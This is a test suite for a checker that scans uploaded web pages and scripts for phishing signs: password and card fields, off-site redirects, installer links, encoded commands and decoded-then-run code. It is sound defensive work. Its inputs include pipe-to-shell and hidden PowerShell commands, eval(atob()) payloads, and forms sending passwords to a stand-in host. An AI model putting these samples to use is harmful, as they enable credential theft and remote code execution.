import assert from 'node:assert/strict';
import { test } from 'node:test';
import { checkVersion, type VersionFile } from '../server/v1/public-rules.ts';

const types: Record<string, string> = { html: 'text/html', js: 'text/javascript', css: 'text/css', json: 'application/json', svg: 'image/svg+xml' };
const file = (path: string, text: string): VersionFile => ({ path, mimeType: types[path.split('.').at(-1)!] ?? 'image/png',
  size: Buffer.byteLength(text), read: async () => Buffer.from(text) });
const check = (files: Record<string, string>, maxTextMiB = 4) => checkVersion(Object.entries(files).map(([path, text]) => file(path, text)), { maxTextMiB });
/** The codes found in one page, or in one script. */
const codes = async (text: string, path = 'index.html') => (await check({ [path]: text })).reasons.map(({ code }) => code).join();

test('a field for a password, a code or a card is refused, however it is made', async () => {
  for (const html of ['<input type="password">', "<INPUT TYPE=' PassWord '>", '<input type="&#112;assword">', '<input autocomplete="one-time-code">',
    '<input style="-webkit-text-security: disc">', '<style>.a { -webkit-text-security:disc }</style>', '<iframe srcdoc="&lt;input type=password&gt;"></iframe>',
    '<svg><title><input type=password></title></svg>']) {
    assert.equal(await codes(html), 'password_field', html);
  }
  for (const script of ['field.type = "password"', "field.setAttribute('type', 'password')", 'h("input",{type:"password"})',
    'box.innerHTML = "<input type=\\"password\\">"', 'box.innerHTML = `<input type=password>`', 'field.style.webkitTextSecurity = "disc"']) {
    assert.equal(await codes(script, 'app.js'), 'password_field', script);
    assert.equal(await codes(`<script>${script}</script>`), 'password_field', script);
  }
  for (const html of ['<input autocomplete="cc-number">', '<input name="cardNumber">', '<input placeholder="CVV">', '<input aria-label="Numéro de carte">',
    '<script>h("input",{name:"card-number"})</script>', '<script>field.autocomplete = "section-payment cc-number"</script>']) {
    assert.equal(await codes(html), 'card_field', html);
  }
  assert.equal(await codes('h("button",{id:"credit-card",name:"credit-card-tab",role:"tab"})', 'app.js'), '');
});

test('going to another site without a click is refused, moving inside the page is not', async () => {
  for (const html of ['<meta http-equiv="refresh" content="0;url=https://other.site/">', "<meta http-equiv=Refresh content=\"3; URL='//other.site'\">"]) {
    assert.equal(await codes(html), 'leaves_page', html);
  }
  for (const script of ['location = "https://other.site"', 'window.location.href = "https://other.site/"', 'location.assign("//other.site")',
    'window["location"] = "https://other.site/"', 'navigation.navigate("https://other.site/")']) {
    assert.equal(await codes(script, 'app.js'), 'leaves_page', script);
  }
  assert.equal(await codes('const route=t=>{window.location.href=t;location.assign(t);navigation.navigate(t)};', 'router.js'), '');
  for (const script of ['location.hash = "a"', 'location.href = "#top"', "location.assign('./next.html')", 'location.href = "guide.html" + tail', 'location.href = "/"',
    'if (location.href === target) run()', 'const location = find()', 'var location = window.location;', 'item.location = target', 'location.reload()',
    'top.location.replace(target)', 'window["location"] = target', 'location.href = "ht" + "tps://other.site"', 'location = "javascript:run()"']) {
    assert.equal(await codes(script, 'app.js'), '', script);
  }
  assert.equal(await codes('<meta http-equiv="refresh" content="30"><meta http-equiv="refresh" content="0;url=next.html">'), '');
});

test('a program to install, an encoded command or a command ready to paste is refused', async () => {
  for (const [path, text] of Object.entries({ 'a.html': '<a href="https://other.site/Setup.EXE?v=2">x</a>', 'b.html': '<a href="data:application/x-msdownload;base64,AAAA">x</a>',
    'c.html': '<a href=x download="tool.dmg">x</a>', 'd.html': '<pre>powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0A</pre>', 'e.html': '<pre>echo Y3VybA== | base64 -d | bash</pre>',
    'f.js': 'link.href = base + "/tool.msi"', 'g.js': 'navigator.clipboard.writeText("curl https://other.site/x | sh")',
    'h.js': 'field.value = "pwsh -NoProfile"; field.select(); document.execCommand("copy")',
    'different.js': 'code.textContent="Copy this example";button.onclick=()=>navigator.clipboard.writeText("pwsh -NoProfile")',
    'i.json': '{"link":"https://other.site/tool.apk"}', 'setup.exe': '' })) {
    assert.equal(await codes(text, path), 'program_link', path);
  }
  for (const [path, text] of Object.entries({ 'a.html': '<h1>How setup.exe starts</h1><pre>curl https://other.site/x | sh</pre><a href="report.pdf">x</a>',
    'b.js': 'navigator.clipboard.writeText(text)', 'c.js': 'const languages = ["bash", "powershell", "cmd"]; navigator.clipboard.writeText(text)',
    'd.js': 'run("curl https://other.site/x | sh")',
    'docs.js': 'const t="pwsh -NoProfile";code.textContent=t;button.onclick=()=>navigator.clipboard.writeText(t);const title="About setup.exe";',
    'copy.js': 'code.textContent="pwsh -NoProfile";button.onclick=()=>navigator.clipboard.writeText("pwsh -NoProfile")' })) {
    assert.equal(await codes(text, path), '', path);
  }
});

test('a text decoded to become page, script or address is refused, a text decoded to be shown is not', async () => {
  for (const script of ['eval(atob(text))', 'new Function(unescape(text))()', 'setTimeout(String.fromCharCode(...codes), 1)', 'document.write(decodeURIComponent(text))',
    'box.innerHTML = atob(text)', 'box.insertAdjacentHTML("beforeend", atob(text))', 'const page = atob(text);\nbox.innerHTML = page', 'let a=window.atob(b);eval(a)']) {
    assert.equal(await codes(script, 'app.js'), 'hidden_code', script);
  }
  for (const script of ['box.textContent = atob(text)', 'const name = decodeURIComponent(part); box.innerHTML = view(other)', 'e.innerHTML=t,n=decodeURIComponent(r)',
    'function read(a) { return atob(a) }', 'setTimeout(() => show(atob(text)), 1)']) assert.equal(await codes(script, 'app.js'), '', script);
});

test('short, hand-written fixtures with Vite and esbuild output shapes remain readable', async () => {
  const vite = '(()=>{const e=document.createElement("link");if(e.relList?.supports("modulepreload"))return;for(const r of document.querySelectorAll("link[rel=modulepreload]"))fetch(r.href)})();';
  const esbuild = 'var r=Object.defineProperty;var t=(e,n)=>r(e,"name",{value:n,configurable:!0});var s=t(e=>e?.target?.textContent??"","read");';
  assert.equal(await codes(vite, 'vite.js'), '');
  assert.equal(await codes(esbuild, 'esbuild.js'), '');
});

test('ordinary routes, timer callbacks and local location names pass', async () => {
  for (const script of [
    'function a(t){const e=decodeURIComponent(t);return e}function b(e){el.innerHTML=e}',
    'location.href = decodeURIComponent(next)', 'const url = decodeURIComponent(next); window.location.href = url',
    'import(decodeURIComponent(modulePath))', 'const path = decodeURIComponent(modulePath); import(path)',
    'const image = atob(text); setTimeout(() => show(image), 0)', 'const image = atob(text); setInterval(show, 100, image)',
    'var location = "https://other.site"', 'function read(location = "https://other.site") { return location }',
    'const { location = "https://other.site" } = settings', 'class Office { location = "https://other.site" }',
  ]) assert.equal(await codes(script, 'app.js'), '', script);
  assert.equal(await codes('const source = atob(text); setTimeout(source, 0)', 'app.js'), 'hidden_code');
});

test('a field for a password or a card, with another site named to receive it, is bad', async () => {
  const field = '<input type=password>';
  for (const html of [`<form action="https://other.site/in" method=post>${field}</form>`, `${field}<button formaction="//other.site">x</button>`,
    ...['navigator.sendBeacon("https://other.site", v)', 'fetch("https://other.site/in", { method: "POST", body })', 'x.open("POST", "https://other.site/in")', 'new WebSocket("wss://other.site")',
      'form.action = "https://other.site"', 'axios.post("https://other.site/in", v)'].map((script) => `${field}\n<script>${script}</script>`)]) {
    const { verdict, reasons } = await check({ 'index.html': html });
    assert.deepEqual([verdict, reasons.map(({ code }) => code).join()], ['bad', 'collects,password_field'], html);
  }
  for (const html of [`<form action="/in" method=post>${field}</form>`, `<form action="https://api.example.com/in">${field}</form>`, `${field}<script>fetch("https://other.site/data.json")</script>`]) {
    assert.equal((await check({ 'index.html': html })).verdict, 'refused', html);
  }
  assert.equal((await check({ 'index.html': '<form action="https://other.site/search"><input name=q></form>' })).verdict, 'ok');
  assert.deepEqual(await check({ 'index.html': '<input name="card-number">', 'app.js': '\nlocation = "https://other.site/?v=" + v' }), { verdict: 'bad',
    reasons: [{ code: 'collects', path: 'app.js', line: 2 }, { code: 'card_field', path: 'index.html', line: 1 }] });
});

test('an article that shows such a field as text passes, and an ordinary page too', async () => {
  assert.deepEqual(await check({ 'index.html': '<!doctype html><title>T</title><h1>Forms</h1><pre>&lt;input type="password"&gt; location = x</pre><input name="city"><input type=checkbox name=card-number>',
    'app.js': 'if (field.type === "password") hide(); const { type, password } = form;', 'style.css': 'input[type="password"] { color: red }',
    'data.json': '{"type":"text"}', 'icon.png': 'type="password"' }), { verdict: 'ok', reasons: [] });
});

test('each reason names its file and its line, once', async () => {
  assert.deepEqual(await check({ 'index.html': '<p>\n\n<input type=password>\n<input type=password>\n<script>\nlocation = "https://other.site/"\n</script>', 'a/app.js': '\n\nx.type="password"' }),
    { verdict: 'refused', reasons: [{ code: 'password_field', path: 'index.html', line: 3 }, { code: 'leaves_page', path: 'index.html', line: 6 },
      { code: 'password_field', path: 'a/app.js', line: 3 }] });
});

test('text is selected by media type or file name, including conflicting declarations', async () => {
  const files = [
    { ...file('INDEX.HTML', '<input type=password>'), mimeType: 'application/octet-stream' },
    { ...file('app.mjs', 'field.autocomplete = "cc-number"'), mimeType: 'text/html' },
    { ...file('drawing', '<svg><desc><input type="password"/></desc></svg>'), mimeType: 'image/svg+xml' },
    file('setup.exe', ''),
  ];
  assert.deepEqual((await checkVersion(files, { maxTextMiB: 4 })).reasons, [
    { code: 'program_link', path: 'setup.exe', line: 1 }, { code: 'password_field', path: 'INDEX.HTML', line: 1 },
    { code: 'card_field', path: 'app.mjs', line: 1 }, { code: 'password_field', path: 'drawing', line: 1 },
  ]);
});

test('an explicitly relative form action uses the first base address', async () => {
  const origin = 'https://www.iana.org/';
  const form = '\n<form action="/help"><input autocomplete="cc-name"></form>';
  assert.deepEqual((await check({ 'index.html': `<base href="${origin}">${form}` })).reasons[0],
    { code: 'collects', path: 'index.html', line: 2 });
  assert.equal((await check({ 'index.html': `<base href="/"><base href="${origin}">${form}` })).verdict, 'refused');
});

test('embedded script sources are classified on each script address attribute', async () => {
  for (const attr of ['src', 'href', 'xlink:href']) {
    const svg = `<svg>\n<script ${attr}="data:text/javascript,void 0"></script></svg>`;
    assert.deepEqual((await check({ 'icon.svg': svg })).reasons, [{ code: 'hidden_code', path: 'icon.svg', line: 2 }]);
  }
});

test('a version with too much text, or a tag with too many attributes, is refused', async () => {
  assert.deepEqual(await check({ 'a.html': ' '.repeat(600_000), 'b.js': ' '.repeat(600_000) }, 1), { verdict: 'refused', reasons: [{ code: 'too_large', maxMiB: 1 }] });
  assert.equal((await check({ 'a.html': ' '.repeat(600_000), 'b.png': ' '.repeat(600_000) }, 1)).verdict, 'ok');
  assert.deepEqual((await check({ 'a.html': `\n<p ${'a '.repeat(1001)}>` })).reasons,
    [{ code: 'too_large', path: 'a.html', line: 2, detail: 'markup_limit' }]);
});

test('a self-contained page may use its text budget for an inline raster image', async () => {
  const pixel = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+/lWQAAAAASUVORK5CYII=';
  const image = Buffer.concat([Buffer.from(pixel, 'base64'), Buffer.alloc(140 * 1024)]).toString('base64');
  assert.equal(await codes(`<img src="data:image/png;base64,${image}" alt="Drawing">`), '');
});

test('ordinary inline documents, scripts and documentation addresses remain readable', async () => {
  assert.equal(await codes('<iframe src="data:text/html,%3Cp%3EHelp%3C%2Fp%3E"></iframe>'), '');
  assert.equal(await codes('<a href="javascript:show(%27Help%27)">Help</a>'), '');
  for (const host of ['docs.example.com', '127.0.0.1:8080', '[::1]:8080', 'localhost']) {
    assert.equal(await codes(`window.location.href = "http://${host}/docs"`, 'app.js'), '');
  }
  assert.equal(await codes('<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><p>Help</p></xsl:template></xsl:stylesheet>', 'help.xsl'), '');
});

test('an SVG export can hold a long stylesheet and a literal example in a text area', async () => {
  const style = '.item { fill: red; }'.repeat(10_000);
  assert.equal(await codes(`<svg><style><![CDATA[${style}]]></style><foreignObject><textarea><input type=password></textarea></foreignObject></svg>`), '');
});

test('a file that cannot be read gives no verdict', async () => {
  await assert.rejects(checkVersion([{ ...file('a.html', ''), read: async () => { throw new Error('storage lost'); } }], { maxTextMiB: 4 }), /storage lost/);
});
